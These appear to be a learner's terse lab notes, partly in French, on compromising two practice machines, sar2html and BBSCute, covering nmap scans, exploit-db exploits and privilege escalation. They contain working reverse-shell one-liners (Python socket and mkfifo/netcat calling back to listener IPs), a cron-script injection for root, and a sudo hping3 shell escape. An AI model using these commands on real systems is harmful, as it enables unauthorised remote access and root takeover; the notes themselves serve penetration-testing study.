# sar2html
**Enumeration**
sudo nmap -sS  -Pn 192.168.182.35                
Starting Nmap 7.92 ( https://nmap.org ) at 2023-04-02 10:54 CEST
Nmap scan report for 192.168.182.35
Host is up (0.029s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Starting Nmap 7.92 ( https://nmap.org ) at 2023-04-02 10:56 CEST
Pre-scan script results:
|_broadcast-avahi-dos: ERROR: Script execution failed (use -d to debug)
Nmap scan report for 192.168.182.35
Host is up (0.028s latency).

PORT   STATE SERVICE
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum: 
|   /robots.txt: Robots file
|_  /phpinfo.php: Possible information file
|_http-csrf: Couldn't find any CSRF vulnerabilities

Robots.txt
http://192.168.182.35/sar2HTML

**Exploit** 
https://www.exploit-db.com/exploits/49344
python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'
nc -lvnp 4444
Elevation de Privilège
cron tab
Excécution d'un cron tab avec root
Write.sh
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.11.0.4 1234 >/tmp/f" >> write.sh

obtenir un shell
 python3 -c "import pty; pty.spawn('/bin/bash')"
cat /root/proof.txt

# BBSCute
sudo nmap -sC -sV -sT -Pn 192.168.182.128
Starting Nmap 7.92 ( https://nmap.org ) at 2023-04-02 16:15 CEST
Nmap scan report for 192.168.182.128
Host is up (0.027s latency).
Not shown: 995 closed tcp ports (conn-refused)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 04:d0:6e:c4:ba:4a:31:5a:6f:b3:ee:b8:1b:ed:5a:b7 (RSA)
|   256 24:b3:df:01:0b:ca:c2:ab:2e:e9:49:b0:58:08:6a:fa (ECDSA)
|_  256 6a:c4:35:6a:7a:1e:7e:51:85:5b:81:5c:7c:74:49:84 (ED25519)
80/tcp  open  http     Apache httpd 2.4.38 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.38 (Debian)
88/tcp  open  http     nginx 1.14.2
|_http-title: 404 Not Found
|_http-server-header: nginx/1.14.2
110/tcp open  pop3     Courier pop3d
|_pop3-capabilities: USER UTF8(USER) LOGIN-DELAY(10) TOP STLS IMPLEMENTATION(Courier Mail Server) UIDL PIPELINING
| ssl-cert: Subject: commonName=localhost/organizationName=Courier Mail Server/stateOrProvinceName=NY/countryName=US
| Subject Alternative Name: email:postmaster@example.com
| Not valid before: 2020-09-17T16:28:06
|_Not valid after:  2021-09-17T16:28:06
|_ssl-date: TLS randomness does not represent time
995/tcp open  ssl/pop3 Courier pop3d
|_pop3-capabilities: USER LOGIN-DELAY(10) TOP PIPELINING IMPLEMENTATION(Courier Mail Server) UTF8(USER) UIDL
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=localhost/organizationName=Courier Mail Server/stateOrProvinceName=NY/countryName=US
| Subject Alternative Name: email:postmaster@example.com
| Not valid before: 2020-09-17T16:28:06
|_Not valid after:  2021-09-17T16:28:06
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.88 seconds

Exploit 48800 CuteNews 2.1.2
python3 48800.py 
Obtention d'un shell
Sudo -l 
(root) NOPASSWD: /usr/sbin/hping3 --icmp
Upload reverse shell
https://github.com/pentestmonkey/php-reverse-shell
Shell interactive avec Python3
python3 -c "import pty; pty.spawn('/bin/bash')"
Une fois le shell obtenu
/usr/sbin/hping3
/bin/sh -p
cat /root/proof.txt










